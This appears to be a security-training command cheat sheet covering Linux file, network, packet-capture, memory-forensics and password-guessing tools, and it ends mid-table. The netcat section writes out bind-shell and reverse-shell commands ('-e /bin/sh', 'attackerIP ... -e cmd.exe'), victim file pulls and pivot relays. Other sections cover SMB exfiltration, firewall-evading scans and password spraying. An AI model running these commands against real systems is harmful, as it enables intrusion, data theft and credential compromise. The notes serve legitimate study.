## File related commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>awk ‘{print “rofl-“ $1}’ wordlist.txt &gt; bucketlist2.txt</td>
<td><p>Adds “rofl-“ to wordlist to create new permutations</p>
<p>Consider other permutations like</p>
<p>rofl.</p>
<p>.rofl</p>
<p>-rofl</p>
<p>rofl-</p>
<p>rofl</p></td>
</tr>
<tr>
<td>find / -name “filename.log” 2&gt;/dev/null</td>
<td><p>Search / for file name</p>
<p>Also output errors to null</p></td>
</tr>
<tr>
<td>find / -<strong>iname</strong> “filename”</td>
<td>Case insensitive search use iname</td>
</tr>
<tr>
<td>find /home/ -name “*.txt” 2&gt;/dev/null</td>
<td>Search for any file ending with *.txt in /home</td>
</tr>
<tr>
<td>find /home /tmp -<strong>iname</strong> “*.txt”</td>
<td>Search in both /home and /tmp for case insensitive files ending in
.txt</td>
</tr>
<tr>
<td>find "$DIRECTORY" -perm /4000</td>
<td>Search for setuid</td>
</tr>
<tr>
<td>find "$DIRECTORY" -perm /2000</td>
<td>Search for setgid</td>
</tr>
<tr>
<td>find "$DIRECTORY" -perm /6000</td>
<td>Search for both setuid and setgid</td>
</tr>
<tr>
<td>file</td>
<td>Get file type</td>
</tr>
<tr>
<td>head</td>
<td>Chain it with -20 to view the first 20 lines in a file</td>
</tr>
<tr>
<td>ls | wc -l</td>
<td><p>Count number of files in a folder.</p>
<p>DO NOT USE ls -l, IT COUNTS MORE THINGS</p></td>
</tr>
<tr>
<td>wc -l</td>
<td>Count number of items, chain it with a command before that</td>
</tr>
<tr>
<td>xxd</td>
<td><p>View file in hex.</p>
<p>Chain it with | head or | tail</p></td>
</tr>
<tr>
<td>zcat</td>
<td>Cat a GZIP compressed file</td>
</tr>
<tr>
<td>zgrep –no-filename &lt;<em>string you’re searching for</em>&gt;
<em>&lt;file you’re searching in&gt;</em></td>
<td>Wrapper around grep to directly search gzip-compressed files</td>
</tr>
<tr>
<td>grep -Pail '(secret|confidential|sensitive)' *</td>
<td><p>-P for Perl regex</p>
<p>-a for searching a binary file as if its text</p>
<p>-i for case insensitive search</p>
<p>-l print only the filename that matches the search</p></td>
</tr>
<tr>
<td>grep -B 10 -A 10 “asdf” &lt;filename&gt;</td>
<td><p>Grep for “asdf” in filename</p>
<p>Then return the 10 lines prior and 10 lines after</p></td>
</tr>
<tr>
<td>grep -v “not found”</td>
<td>Add this to end of command to return results that DO NOT contain
“not found”.</td>
</tr>
<tr>
<td>exiftool</td>
<td></td>
</tr>
<tr>
<td>sha256sum &lt;filename&gt;</td>
<td>Get sha256 of a file</td>
</tr>
<tr>
<td>xxd &lt;filename&gt;</td>
<td>View file in hex</td>
</tr>
<tr>
<td>sed -i 's/H/h/g' copied-file.txt</td>
<td>Modify a file to change all capital H to under case h</td>
</tr>
<tr>
<td>7z x -o/sec401/labs/4.2/7zip-contents
/media/sec401/CDROM/energy-monitoring-source.7z</td>
<td><p>Unzip using 7z</p>
<p>No space after -o!</p></td>
</tr>
<tr>
<td>umask</td>
<td><p>Default umask is 0022</p>
<p>0666 (rw-rw-rw-)</p>
<p>0755 (rwxr-xr-x)</p>
<p>0777 (rwxrwxrwx)</p></td>
</tr>
<tr>
<td><p>Chmod u+s &lt;filename&gt;</p>
<p>Chmod u+x &lt;filename&gt;</p></td>
<td><p><strong>Setuid</strong></p>
<p>Allows a user to execute that file or program with the permission of
the owner of that file</p>
<p>Need +x to execute</p>
<p>Can set on directory also to apply setuid to all files in it</p></td>
</tr>
<tr>
<td><p>Chmod g+s &lt;filename&gt;</p>
<p>Chmod g+x &lt;filename&gt;</p></td>
<td><p><strong>Setgid</strong></p>
<p>Allows a user to execute that file or program with the permission of
the group of that file</p>
<p>Need +x to execute</p>
<p>Can set on directory also to apply setgid to all files in it</p></td>
</tr>
<tr>
<td>chmod +t mydir2</td>
<td><p><strong>Sticky bit</strong></p>
<p>When this is set on a directory, the files in that directory can only
be removed by the owner</p></td>
</tr>
<tr>
<td>/etc/nginx/nginx.conf</td>
<td>Config file for nginx</td>
</tr>
<tr>
<td>Cat /etc/rsyslog.conf</td>
<td><p>Rsyslog config file</p>
<p>Look for $IncludeConfig to see what other config files are
included.</p></td>
</tr>
<tr>
<td>cut -d ‘-‘ -f 1</td>
<td>Cut using delimeter -, return second column</td>
</tr>
<tr>
<td>sqlite3 db.sqlite3 “.dump”</td>
<td>Access .sqlite3 files</td>
</tr>
<tr>
<td>jq . customer.json</td>
<td>Read json file</td>
</tr>
<tr>
<td>jq “length” customer.json</td>
<td>Get number of lines in json file</td>
</tr>
</tbody>
</table>

## GPG related commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>gpg –full-generate-key</td>
<td><p>Generate key using GPG</p>
<p>Follow instructions and use default if required.</p></td>
</tr>
<tr>
<td>gpg –list-keys</td>
<td></td>
</tr>
<tr>
<td>gpg –list-secret-keys</td>
<td></td>
</tr>
<tr>
<td>gpg --sign --armor --output copied-file.txt.asc --detach-sig
copied-file.txt</td>
<td><p>Sign a file</p>
<p>--sign directs GPG to create a digital signature for a file</p>
<p>--armor specify that the output should be in ASCII armor format</p>
<p>--output copied-file.txt.asc to define output file as
copied-file.txt.asc, which holds the generated signature</p>
<p>--detach-sig signature will be created separately from the file
content and stored in the .asc file</p></td>
</tr>
<tr>
<td>gpg --list-packets /media/sec401/CDROM/Readme.txt.asc</td>
<td><p>Parse the components of the ASCII armored .asc file</p>
<p>Look at the “encrypted with RSA key, ID xxx” section.</p>
<p>That identifies which RSA key was used to encrypt. And also how many
RSA keys were used to encrypt.</p></td>
</tr>
</tbody>
</table>

## Process related commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>ps</td>
<td>List processes for current session</td>
</tr>
<tr>
<td>ps -fww</td>
<td>View more stuff in wide format</td>
</tr>
<tr>
<td>Ps -fwwe</td>
<td>View all processes in wide format</td>
</tr>
<tr>
<td>CTRL + \</td>
<td>Force quit running process if you’re stuck in terminal</td>
</tr>
<tr>
<td>kill &lt;pid&gt;</td>
<td>Kill process</td>
</tr>
<tr>
<td>Kill -9 &lt;pid&gt;</td>
<td>Force kill process</td>
</tr>
<tr>
<td>ps aux | grep &lt;keyword&gt; | grep -v grep | awk '{print $2}' |
xargs -r kill</td>
<td>Mass kill process based on keyword</td>
</tr>
<tr>
<td><p>CTRL + Z</p>
<p>jobs</p></td>
<td><p>Pause a running process</p>
<p>Then view it using jobs</p></td>
</tr>
<tr>
<td>bg</td>
<td>Resume a paused process</td>
</tr>
<tr>
<td>fg</td>
<td>Bring a backgrounded process to the foreground</td>
</tr>
<tr>
<td>systemctl status cron</td>
<td>View the status of cron service</td>
</tr>
</tbody>
</table>

## Cron related commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>crontab -l</td>
<td>View current user jobs</td>
</tr>
<tr>
<td>cat /etc/crontab</td>
<td></td>
</tr>
<tr>
<td><p>ls /etc/cron.hourly/</p>
<p>ls /etc/cron.daily/</p>
<p>ls /etc/cron.weekly/</p>
<p>ls /etc/cron.monthly/</p>
<p>ls /etc/cron.d/</p></td>
<td>View cron jobs</td>
</tr>
<tr>
<td>crontab -e -u username</td>
<td><p>Edit user’s crontab</p>
<p>Remove -u username if you want to edit the current user’s one
only</p></td>
</tr>
<tr>
<td>sudo nano /etc/crontab</td>
<td>Modify system-wide crontab</td>
</tr>
</tbody>
</table>

## Network & DNS related commands

| **Command** | **Tips** |
|----|----|
| ssh -p \<port number\> \<username\>@\<ipaddress\> |  |
| ip a | View ipconfig |
| ping -c 4 x.x.x.x | Ping the IP 4 times |
| sudo ip addr add 10.10.10.10/24 dev eth0 | Set static IP on eth0 |
| sudo ip addr remove 10.10.10.10/24 dev eth0 | Remove static IP on eth0 |
| dig +short @x.x.x.x MX abc.com | Check DNS server for MX records belonging to abc.com |
| dig + short @x.x.x.x CNAME autodiscover.abc.com | Check DNS server for CNAME records belonging to abc.com |

## SMB Related Commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>smbclient -L //x.x.x.x -U username%password</td>
<td>List SMB folder</td>
</tr>
<tr>
<td>Smbclient -L //x.x.x.x/ -N</td>
<td>Anonymous access to SMB folder</td>
</tr>
<tr>
<td>smbclient //x.x.x.x -U username%password</td>
<td>Connect to SMB folder</td>
</tr>
<tr>
<td><p>Inside smbclient</p>
<p>ls</p>
<p>cd</p>
<p>get</p>
<p>tar c asdf.tar</p>
<p>quit</p>
<p>put payload.exe</p></td>
<td><p>“get” to download a file</p>
<p>“tar” to download directory</p>
<ul>
<li><p>c to create tar archive.</p></li>
<li><p><strong>Once downloaded, tar xf asdf.tar on attacker machine to
unzip.</strong></p></li>
</ul></td>
</tr>
<tr>
<td><p>Inside smbclient</p>
<p>cd folder\path\to\exfil</p>
<p>tar c asdf.tar</p>
<p>get asdf.tar</p>
<p>quit</p>
<p>tar xf asdf.tar</p></td>
<td></td>
</tr>
<tr>
<td><p>Inside smbclient</p>
<p>prompt OFF</p>
<p>mget *.txt</p></td>
<td>Mass download all .txt files</td>
</tr>
<tr>
<td><p>Inside smbclient</p>
<p>mask “”</p>
<p>recurse ON</p>
<p>prompt OFF</p>
<p>cd ‘folder\path\to\exfil’</p>
<p>lcd ‘~\local\path\to\download\</p>
<p>mget *</p></td>
<td>Mass download a folder</td>
</tr>
<tr>
<td>rpcclient -U username%password x.x.x.x</td>
<td>Connect to SMB folder using rpcclient</td>
</tr>
<tr>
<td><p>In rpcclient shell:</p>
<p>enumdomusers</p>
<p>queryuser RID</p></td>
<td><p>Enumerate users, then their details</p>
<p>Other commands to consider:</p>
<p>getdompwinfo</p>
<p>getdompolicy</p>
<p>getdc</p>
<p>enumdomgroups</p>
<p>querygroup RID</p>
<p>querygroupmem RID</p></td>
</tr>
<tr>
<td>rpcclient -U username%password x.x.x.x -c ‘netshareenum’</td>
<td></td>
</tr>
</tbody>
</table>

## Nmap & MassScan Network Enum Commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>ls /usr/share/nmap/scripts/</td>
<td>Location of nmap NSE scripts</td>
</tr>
<tr>
<td>find / -name “*.nse” 2&gt;/dev/null</td>
<td>Find nmap NSE scripts</td>
</tr>
<tr>
<td>sudo nmap -n -sT -sV -p 1-65535 x.x.x.x</td>
<td>Scan all ports</td>
</tr>
<tr>
<td>sudo nmap -n -sC -p 27017 x.x.x.x</td>
<td>Run common NSE scripts on IP address x.x.x.x port 27017, mongodb
port</td>
</tr>
<tr>
<td>sudo nmap -n -sV --script mongodb-databases -p 27017 x.x.x.x</td>
<td>Run mongodb script</td>
</tr>
<tr>
<td>sudo nmap -n -sT -sC -p 139, 445 x.x.x.x</td>
<td>Run scripts against SMB ports to get NetBIOS info of machine</td>
</tr>
<tr>
<td>sudo nmap -n -sV --script http-enum -p 80, 443 x.x.x.x</td>
<td>Run http enum script on ports 80 and 443</td>
</tr>
<tr>
<td>sudo nmap -sS -vv -n -Pn -g 88 x.x.x.x</td>
<td>Bypass Windows filtering using fake source port</td>
</tr>
<tr>
<td>sudo nmap -6 hostname</td>
<td>Bypass restrictions using IPv6</td>
</tr>
<tr>
<td>sudo nmap -n -sF -p 1-100 -T4 x.x.x.x</td>
<td>Bypass firewall filtering using FIN scan</td>
</tr>
<tr>
<td>sudo nmap -vv -n -sA -Pn -T4 --reason x.x.x.x</td>
<td>Bypass firewall filtering using TCP ACK scan</td>
</tr>
<tr>
<td>masscan -p 443 --rate 10000 -oL output.txt x.x.x.x/16</td>
<td><p>--rate send 10,000 packets per second</p>
<p>-oL means output in list format</p>
<p>Last column in output.txt is Unix time.</p>
<p>Convert last column with:</p>
<p>date -d ‘@xxxxxxxxx’</p></td>
</tr>
<tr>
<td>awk /open/ {print $4}’ output.txt &gt; scanthis.txt</td>
<td>Convert output.txt to IP address only in scanthis.txt</td>
</tr>
<tr>
<td>tls-scan –port=443 –cacert=/opt/tls-scan/ca-bundle.crt -o
tlsinfo.json &lt; scanthis.txt</td>
<td><p>--cacert specifies path of root CA cert bundle to verify
certificates</p>
<p>-o to save output</p>
<p>&lt; Scanthis.txt contains list of IP addresses to scan</p></td>
</tr>
<tr>
<td>jq ‘.ip + “ “ + .certificateChain[].subjectCN’ tlsinfo.json</td>
<td>.ip + certificatechain = select IP and cert chain fields for each
record in JSON file with space in between</td>
</tr>
</tbody>
</table>

## ssh & xfreerdp Commands

| **Command** | **Tips** |
|----|----|
| xfreerdp /u:username /p:password /v:computer | RDP into machine |
| ssh username@ipaddress -p 22 | SSH into machine with username and password over port 22 |
| ssh -i ‘private key’ username@ipaddress | SSH into machine using private key |

## Base64 conversion in bash

| **Command**                              | **Tips**                  |
|------------------------------------------|---------------------------|
| echo ‘xxxxxx’ \| base64 -decode          | Base64 decode xxxxxxx     |
| echo -n ‘hello world’ \| base64          | Base64 encode xxxxxxx     |
| openssl enc -base64 -d \<\<\< yyyyyyyy   | Base64 decode yyyyyyy     |
| Openssl enc -base64 \<\<\< ‘hello world’ | Base64 encode hello world |

## EyeWitness Commands

| **Command** | **Tips** |
|----|----|
| /opt/eyewitness/Python/EyeWitness.py –web -f input.txt --prepend-https | Eyewitness to enumerate websites |

## NETCAT Commands

<table>
<colgroup>
<col style="width: 47%" />
<col style="width: 52%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>nc -nvlp 8088</td>
<td><p>Listen on port 8088</p>
<p>-n don’t resolve host names</p>
<p>-v verbose</p>
<p>-l listen</p>
<p>-p port</p></td>
</tr>
<tr>
<td>nc x.x.x.x yy</td>
<td>Connect to x.x.x.x on port yy</td>
</tr>
<tr>
<td><p><u>On victim</u></p>
<p>Get-Content text.txt | nc -l -p 1234</p>
<p><u>On attacker</u></p>
<p>nc 10.10.10.15 1234 &gt; text.txt</p></td>
<td>Pull file from victim to attacker</td>
</tr>
<tr>
<td><p><u>On victim</u></p>
<p>nc -l -p 1234 | Out-File -FilePath received.txt</p>
<p><u>On attacker</u></p>
<p>cat received.txt | nc 10.10.10.15 1234</p></td>
<td>Push file from attacker to victim</td>
</tr>
<tr>
<td><p><u>On Linux victim</u></p>
<p>nc -l -p 4444 -e /bin/sh (<em>or cmd.exe</em>)</p>
<p><u>On attacker</u></p>
<p>Nc 10.10.10.20 4444</p></td>
<td>Backdoor</td>
</tr>
<tr>
<td><p><u>On attacker</u></p>
<p>nc -lvnp 8888</p>
<p><u>On Windows victim</u></p>
<p>nc attackerIP 8888 -e cmd.exe (<em>or /bin/sh</em>)</p></td>
<td>Reverse shell</td>
</tr>
<tr>
<td><p><u>On Linux Pivot Machine</u></p>
<p>mkfifo namedpipe</p>
<p>ls -l namedpipe</p>
<p>ns -l -p 8080 &lt; namedpipe | nc targetIP targetPort &gt;
namedpipe</p>
<p><u>On attacker machine</u></p>
<p>curl http://linuxPivotMachine:8080</p></td>
<td><p>Simple Relay</p>
<p>Attacker 🡪 Linux Pivot 🡪 Target web server</p></td>
</tr>
<tr>
<td><p><u>On Attacker 1 Terminal</u></p>
<p>mkfifo attackerpipe</p>
<p>nc -nv -l -p 11111 &lt; attackerpipe | nc -nv -l -p 8080 &gt;
attackerpipe</p>
<p><u>On Linux Pivot Machine</u></p>
<p>mkfifo pivotpipe</p>
<p>nc -nv attacker1IP 11111 &lt; pivotpipe | nc -nv targetIP targetPort
&gt; pivotpipe</p>
<p><u>On Attacker 2 Terminal</u></p>
<p>curl http://127.0.0.1:8080</p></td>
<td><p>Reverse TCP Pivot</p>
<p>Attacker 2 Terminal 🡪Attacker 1 Terminal 🡨 Linux Pivot 🡪 Target web
server</p>
<p>TCP Relay</p></td>
</tr>
</tbody>
</table>

## Python Commands

| **Command**                     | **Tips** |
|---------------------------------|----------|
| python -m SimpleHTTPServer 8080 |          |
| python3 -m http.server 8080     |          |

## Logs Analysis Related Commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>nfdump -R xxx</td>
<td>Read netflow using nfdump</td>
</tr>
<tr>
<td>grep keyword access.log</td>
<td>Search for “keyword” in access.log</td>
</tr>
<tr>
<td>awk ‘/keyword/ {print $1, $3, $7}’ access.log</td>
<td><p>Search for keyword, then print columns 1, 3 and 7</p>
<p>Time, source IP, URL accessed</p></td>
</tr>
<tr>
<td>TZ=America/Los_Angeles ‘/keyword/ {print “%T”, $1), $3, $7}’
access.log</td>
<td>Convert first column into America timestamp</td>
</tr>
<tr>
<td>./findbeacons.py -i 5 -c 10 x.x.x.x access.log</td>
<td><p>Specific tool from SEC504 to look for beacons</p>
<p>-i for intervals, 5 seconds</p>
<p>-c to look for a minimum no. of beacons</p>
<p>x.x.x.x to look for traffic FROM host x.x.x.x</p>
<p>Look for large number of beacons, or low number of beacons!</p></td>
</tr>
<tr>
<td>awk ‘/beacon.website.com/ {print $3}’ access.log | sort -u</td>
<td>Look for unique victim hostnames beaconing to
beacon.website.com</td>
</tr>
</tbody>
</table>

## Docker Related Commands

| **Command** | **Tips** |
|----|----|
| sudo docker container list | List docker containers |
| sudo docker exec \<containerID\> \<bash command\> | Execute commands in docker containers |
| sudo docker exec -it \<containerID\> bash | Terminal access into the container |
| docker logs \<containerID\> -f | View docker logs in real time, inside shell |

## tcpdump commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>sudo tcpdump -n -i eth0 udp port 53</td>
<td>Listen on UDP port 53</td>
</tr>
<tr>
<td>tcpdump -n -r yyy.pcap “tcp port 80”</td>
<td>Get tcp port 80 packets</td>
</tr>
<tr>
<td>tcpdump -n -r yyy.pcap “host x.x.x.x”</td>
<td>Get packets with host x.x.x.x involved</td>
</tr>
<tr>
<td>tcpdump -n -r yyy.pcap “tcp port 80 &amp;&amp; dst host
x.x.x.x”</td>
<td>Get packets with tcp port 80, destination host x.x.x.x</td>
</tr>
<tr>
<td>tcpdump -n -r yyy.pcap “host x.x.x.x and not tcp port 80 and not tcp
port 443”</td>
<td>Get packets with host x.x.x.x but without ports 80 and 443.</td>
</tr>
<tr>
<td>tcpdump -n -r yyy.pcap dst host x.x.x.x | cut -d ‘ ‘ -f 3 | cut -d
‘.’ -f 1-4 | sort-u</td>
<td><p>Print packets from yyy.pcap with dst host x.x.x.x</p>
<p>First cut is to return third space-delimited field from tcpdump
output, which is IP and port number</p>
<p>Second cut is to return only IP address</p>
<p>Then sort unique.</p></td>
</tr>
<tr>
<td><p>for octet in 2 3 103 105 107 108 109;</p>
<p>do TZ=PST8PDT tcpdump -tttt -n -r yyy.pcap -c 1 “ src host
172.16.42.$octet and dst host 167.172.201.123” 2&gt;/dev/null;
done</p></td>
<td><p>Octet = list of numbers to iterate across, in this case is last
octet of each “compromised” source IP</p>
<p>TZ=PST8PDT to display normal timestamp</p>
<p>-tttt to show timestamps in HH:MM:SS.SSSS forma</p>
<p>-n don’t resolve host or port numbers</p>
<p>-r read packet</p>
<p>-c 1 stop after finding first packet that matches filter</p>
<p>src host 172.16.42.$octet for source host with $octet defined
initially</p>
<p>dst host is the dest endpoint</p>
<p>2&gt;/dev/null to discard irrelevant output</p>
<p>done to end the for loop</p></td>
</tr>
</tbody>
</table>

## TCPDump Switches

<table>
<colgroup>
<col style="width: 25%" />
<col style="width: 74%" />
</colgroup>
<thead>
<tr>
<th>-n</th>
<th>Don’t resolve hostname</th>
</tr>
</thead>
<tbody>
<tr>
<td>-r</td>
<td>Read existing pcap file</td>
</tr>
<tr>
<td>-w</td>
<td>Write to a pcap file, can be used to create new smaller pcaps with
-r</td>
</tr>
<tr>
<td>-i</td>
<td>Specify interface to sniff</td>
</tr>
<tr>
<td>-D</td>
<td>Display interfaces</td>
</tr>
<tr>
<td>-w</td>
<td>Write to file</td>
</tr>
<tr>
<td>-c</td>
<td>Count number of packets to capture</td>
</tr>
<tr>
<td>-X</td>
<td>Show packet contents in hex and ASCII</td>
</tr>
<tr>
<td>-e</td>
<td>Display ethernet header data</td>
</tr>
<tr>
<td>-v</td>
<td>Display verbose output</td>
</tr>
<tr>
<td>-t</td>
<td>Remove time column</td>
</tr>
<tr>
<td>-#</td>
<td>Display line/packet number</td>
</tr>
<tr>
<td>src host</td>
<td>Source IP address</td>
</tr>
<tr>
<td>dst host</td>
<td>Destination IP address</td>
</tr>
<tr>
<td>host</td>
<td>For either source or destination IP address</td>
</tr>
<tr>
<td>src port</td>
<td>Source port</td>
</tr>
<tr>
<td>dst port</td>
<td>Destination port</td>
</tr>
<tr>
<td>not</td>
<td>Can be used with “src host not x.x.x.x” or dst port not
x.x.x.x”</td>
</tr>
<tr>
<td>Ether host aa:bb:cc:dd</td>
<td>Filter by MAC address</td>
</tr>
<tr>
<td>tcp[13] = 0x02</td>
<td>Show SYN packets only</td>
</tr>
<tr>
<td>tcp[13] = 0x12</td>
<td>Show SYN-ACK packets only</td>
</tr>
<tr>
<td>tcp[13] &amp; 32 !=0</td>
<td>Show URG packets only</td>
</tr>
<tr>
<td>tcp[13] &amp; 8!=0</td>
<td>Show PSH packets only</td>
</tr>
<tr>
<td>tcp[13] &amp; 4!=0</td>
<td>Show RST packets only</td>
</tr>
<tr>
<td>tcp[13] &amp; 1!=0</td>
<td>Show FIN packets only</td>
</tr>
<tr>
<td>tcp[13] &amp; 0x05 != 0</td>
<td>Show FIN, RST or both packets</td>
</tr>
<tr>
<td>()</td>
<td>Parentheses</td>
</tr>
<tr>
<td>!=</td>
<td>Not equals</td>
</tr>
<tr>
<td>&amp;&amp; or and</td>
<td>And</td>
</tr>
<tr>
<td>|| or or</td>
<td>or</td>
</tr>
<tr>
<td><p>Tcp</p>
<p>Ip</p>
<p>Ip6</p>
<p>Arp</p>
<p>Udp</p>
<p>icmp</p></td>
<td>Specific traffic type only</td>
</tr>
<tr>
<td>Net x.x.x.x/24</td>
<td>Subnet /24</td>
</tr>
</tbody>
</table>

Always run tcpdump with -n

## Wireshark

### Wireshark Tips

<table>
<colgroup>
<col style="width: 37%" />
<col style="width: 62%" />
</colgroup>
<thead>
<tr>
<th>Starting investigations</th>
<th><p>Look at Statistics &gt; Protocol Hierarchy to get a feel of
protocols in use</p>
<p>Look at Statistics &gt; Conversations to get a feel of traffic
flow.</p>
<p>Look at Statistics &gt; Endpoints to look at endpoints.</p>
<p>Click Ethernet + tick Name Resolution to resolve MAC
addresses</p></th>
</tr>
</thead>
<tbody>
</tbody>
</table>

### 

### Starting Wireshark

| sudo wireshark \<packet name\> & | Start wireshark and load the packet |
|----|----|
| Sudo wireshark 2\>/dev/null & | Start wireshark in the background and pipe errors into null |

### Wireshark Operators

| ip.src              |                                                     |
|---------------------|-----------------------------------------------------|
| ip.dst              |                                                     |
| ip.addr             | Src or dst contains this IP address                 |
| tcp.srcport         |                                                     |
| tcp.dstport         |                                                     |
| tcp.port            |                                                     |
| ==                  | Equals                                              |
| &&                  | And                                                 |
| \|\|                | Or                                                  |
| !                   | Not                                                 |
| !=                  | not equal                                           |
| \>                  | Greater than                                        |
| \<                  | Less than                                           |
| \>=                 | Greater than or equal                               |
| \<=                 | Less than or equal                                  |
| ()                  | Parantheses                                         |
| contains            | Example, sip.To contains “a1762”                    |
| matches             | Example, http.host matches “acme\\.(org\|com\|net)” |
| dns                 | Filter for dns                                      |
| ftp.response        | Filter for FTP response                             |
| ip.fragment.overlap | Filter for ip fragment overlap                      |
| udp.checksum_bad    | Filter for UDP packets with bad checksum            |

### Wireshark Example Queries

| Filter DNS query contains string | dns.qry.name contains “string” |
|----|----|
| Filter for all ARP requests | arp.opcode == 1 |
| Filter ICMP echo reply with padded lengths | icmp.type == 0 && ip.len \< 46 for icmp echo |
| Filter for DNS query name with regex | dns.qry.name matches "^evil" |

### Useful Functions

<table>
<colgroup>
<col style="width: 34%" />
<col style="width: 65%" />
</colgroup>
<thead>
<tr>
<th>File &gt; Export Objects &gt; Protocol</th>
<th>Export files from specific protocol</th>
</tr>
</thead>
<tbody>
<tr>
<td>Edit &gt; Preferences &gt; Protocols &gt; TLS &gt; Pre Master Secret
log</td>
<td>Decrypt TLS sessions with a key log file</td>
</tr>
<tr>
<td>Analyze &gt; Display Filter Expression</td>
<td>Scroll to ipv4 and see the filters available !</td>
</tr>
<tr>
<td>Statistics &gt; Conversations</td>
<td>View traffic in summarized detail</td>
</tr>
<tr>
<td>Statistics &gt; Endpoints</td>
<td>View endpoints in table format</td>
</tr>
<tr>
<td>Statistics &gt; Packet Length</td>
<td>To look for out of the ordinary packet sizes</td>
</tr>
<tr>
<td>Packet List</td>
<td><p>If you follow TCP or HTTP stream, and content is URL encoded</p>
<p>Look into the Packet details instead, it should not be encoded in
there.</p></td>
</tr>
</tbody>
</table>

## Volatility3 Memory Analysis commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>vol -q -f xxx.mem windows.netscan.NetScan</td>
<td>Scan windows memory for network connections</td>
</tr>
<tr>
<td>vol -q -f xxx.mem windows.pstree.PsTree</td>
<td>List process in tree</td>
</tr>
<tr>
<td>vol -q -f xxx.mem windows.pslist.PsList</td>
<td>List process in list</td>
</tr>
<tr>
<td>vol -q -f xxx.mem windows.cmdline.CmdLine</td>
<td>List command lines in process memory</td>
</tr>
<tr>
<td>vol -q -f xxx.mem windows.filescan.FileScan</td>
<td>List files</td>
</tr>
<tr>
<td>vol -q -f xxx.mem windows.dlllist.DllList</td>
<td>List DLLs</td>
</tr>
<tr>
<td>vol -q -f xxx.mem windows.pstree.malfind</td>
<td>List potential malicious content in memory. Look for PAGE_EXECUTE_READWRITE, MZ at start of file header, weird process name & weird parent process.</td>
</tr>
</tr>
<tr>
<td><p>for plugin in</p>
<p>windows.netscan.NetScan windows.pstree.PsTree</p>
<p>windows.pslist.PsList windows.cmdline.CmdLine
windows.filescan.FileScan windows.dlllist.DllList; do vol -q -f xxx.mem
$plugin &gt; IH.$plugin.txt; done</p></td>
<td>Combine all of them to output to separate files</td>
</tr>
<tr>
<td>strings xxx.mem &gt; IH-strings-ASCII.txt</td>
<td>Extract all ASCII strings in memdump</td>
</tr>
<tr>
<td>strings -e l xxx.mem &gt; IH-strings-UL16</td>
<td><p>Extract all Unicode 16 bit little endian strings</p>
<p>-e L , but its small l</p></td>
</tr>
<tr>
<td>strings -e b xxx.mem &gt; IH-strings-UB16</td>
<td>Extract all Unicode 16 bit big endian strings</td>
</tr>
<tr>
<td>grep -i -h ‘windows\\system32\\analytics’ IH-strings*.txt | sort
-u</td>
<td><p>-i for case insensitive</p>
<p>-h for omitting file name info</p></td>
</tr>
<tr>
<td>grep -C 5 xxx.exe IH-windows.dlllist.DllList.txt</td>
<td>-C 5 to show 5 lines of context before and after each string
match</td>
</tr>
</tbody>
</table>

## Password Guessing NETWORK LEGBA Commands

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>legba -C credentials.txt -T x.x.x.x http.basic</td>
<td><p>Assuming credentials.txt has username:password</p>
<p>-C for file that includes username &amp; password separated by
colon</p>
<p>Password guessing for HTTP Basic.</p></td>
</tr>
<tr>
<td>legba -U root -P password -T x.x.x.x mysql</td>
<td><p>Single guess</p>
<p>-U for username</p>
<p>-P for password</p>
<p>-T for target</p></td>
</tr>
<tr>
<td>legba -U root -P common.txt -T x.x.x.x mysql</td>
<td><p>Password guessing</p>
<p>-U for username</p>
<p>-P also to input dictionary list of passwords</p>
<p>-T for target</p></td>
</tr>
<tr>
<td>legba -U usernames.txt -P password -T x.x.x.x smb</td>
<td><p>Password spraying</p>
<p>-U to input dictionary list of usernames</p>
<p>-P for password</p>
<p>-T for target</p></td>
</tr>
<tr>
<td>curl -s <a href="http://x.x.x.x/">http://x.x.x.x/</a> --data
‘search=@’ | grep ‘@xxxx.com’ | cut -d@ -f1 | sed ‘s/.*&lt;td&gt;//’
&gt; users.txt</td>
<td><p>If need to create a password list</p>
<p>And if a website returns a list of emails in a list</p>
<p>And you want to only take the first part of email</p></td>
</tr>
</tbody>
</table>

## Password Guessing HASHCAT Commands

If need to merge passwd and shadow, look at Wordlists Commands section

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>hashcat xxx.hashes --identify</td>
<td>Identify hashes in .hashes file</td>
</tr>
<tr>
